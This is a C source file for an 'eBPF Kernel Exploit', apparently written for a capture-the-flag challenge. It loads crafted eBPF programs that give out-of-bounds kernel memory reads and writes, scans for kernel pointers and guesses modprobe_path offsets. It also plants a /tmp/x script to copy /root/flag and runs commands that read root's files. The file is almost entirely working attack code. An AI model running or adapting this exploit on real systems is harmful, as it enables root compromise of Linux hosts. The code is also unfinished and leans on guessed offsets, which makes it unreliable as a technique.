#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;
char log_buf[4096];

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {
        .prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n,
        .license = (uint64_t)"GPL", .log_level = 0
    };
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d,
                        .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];

    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);

    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n;
    p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);

    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);

    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;

    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];

    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);

    /* value to write */
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);

    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);

    p[j1].off = end - j1 - 1;

    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0;
    uint64_t v[32] = {0};
    v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd);
    close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0;
    uint64_t v[32] = {0};
    v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd);
    close(fd);
}

/* Kernel offsets for 6.12.x - need to find dynamically */
#define KERNEL_BASE_SCAN_START 0xffffffff80000000ULL
#define MODPROBE_PATH_OFFSET   0x1c78d40  /* Approximate, needs finding */

int main() {
    printf("=== eBPF Kernel Exploit ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] Map fd: %d\n", mfd);

    /* Find kernel pointers in heap */
    printf("[*] Scanning heap for kernel pointers...\n");
    uint64_t kptr = 0;
    int64_t kptr_off = 0;
    for (int64_t off = 0; off < 0x10000; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 48) == 0xffff) {
            printf("    +0x%lx: 0x%lx\n", off, v);
            if (kptr == 0) { kptr = v; kptr_off = off; }
            if (off > 0x200 && kptr != 0) break;
        }
    }

    if (kptr == 0) {
        printf("[-] No kernel pointers found!\n");
        close(mfd);
        return 1;
    }

    printf("[+] Found kernel pointer: 0x%lx at offset +0x%lx\n", kptr, kptr_off);

    /* Calculate kernel base - scan for known values */
    /* In Linux kernel, modprobe_path is at a known offset from kernel base */

    /* For now, let's try to find init_task or another known structure */
    /* We can search for the string "/sbin/modprobe" in kernel memory */

    printf("[*] Searching for modprobe_path...\n");

    /* modprobe_path is typically at kbase + some_offset */
    /* Let's estimate kernel base from the leaked pointer */
    uint64_t estimated_kbase = kptr & 0xffffffffff000000ULL;  /* Rough estimate */

    printf("[*] Estimated kernel base: 0x%lx\n", estimated_kbase);

    /* Common offsets to try for modprobe_path */
    uint64_t offsets[] = {
        0x1c78d40, 0x1c78d00, 0x1c78dc0,  /* Common offsets */
        0x1c50000, 0x1c60000, 0x1c70000, 0x1c80000,
        0x1d00000, 0x1e00000, 0x1f00000,
        0x2000000, 0x2100000, 0x2200000,
    };

    /* Try to find modprobe_path by scanning for "/sbin/modprobe" or "/bin/..." */
    printf("[*] Trying to locate modprobe_path...\n");

    /* First, let's see what's near our leaked pointers */
    printf("[*] Dumping memory near map allocation...\n");
    for (int64_t off = 0; off < 0x200; off += 8) {
        uint64_t v = arb_read(off);
        if (v != 0) {
            printf("    +0x%lx: 0x%lx", off, v);
            /* Check if printable ASCII */
            char *c = (char*)&v;
            int printable = 1;
            for (int i = 0; i < 8 && c[i]; i++) {
                if (c[i] < 0x20 || c[i] > 0x7e) { printable = 0; break; }
            }
            if (printable && v != 0) printf(" \"%.8s\"", c);
            printf("\n");
        }
    }

    /* Craft payload: write "/tmp/x" to modprobe_path */
    /* First we need to find the exact address */

    /* For now, let's try to escalate by directly modifying credentials */
    /* We need to find current task_struct */

    printf("\n[*] Attempting privilege escalation...\n");

    /* Try writing to estimated modprobe_path locations */
    /* Note: This is speculative without exact offset */

    /* Create trigger script */
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'cp /root/flag /tmp/flag 2>/dev/null' >> /tmp/x");
    system("echo 'chmod 777 /tmp/flag' >> /tmp/x");
    system("chmod +x /tmp/x");

    /* Also try to read the flag directly if readable */
    system("cat /root/flag 2>/dev/null");
    system("ls -la /root/ 2>/dev/null");

    printf("[*] Searching kernel memory for modprobe_path string...\n");

    /* Try different kernel base assumptions */
    for (uint64_t base = 0xffffffff80000000ULL; base < 0xffffffffc0000000ULL; base += 0x200000) {
        /* Calculate offset from our map to this address */
        /* This requires knowing map's kernel address, which we don't have directly */
        /* We need a different approach */
        break;
    }

    printf("[*] Done.\n");
    printf("[*] Check /tmp/flag or try: cat /tmp/flag\n");

    close(mfd);
    return 0;
}
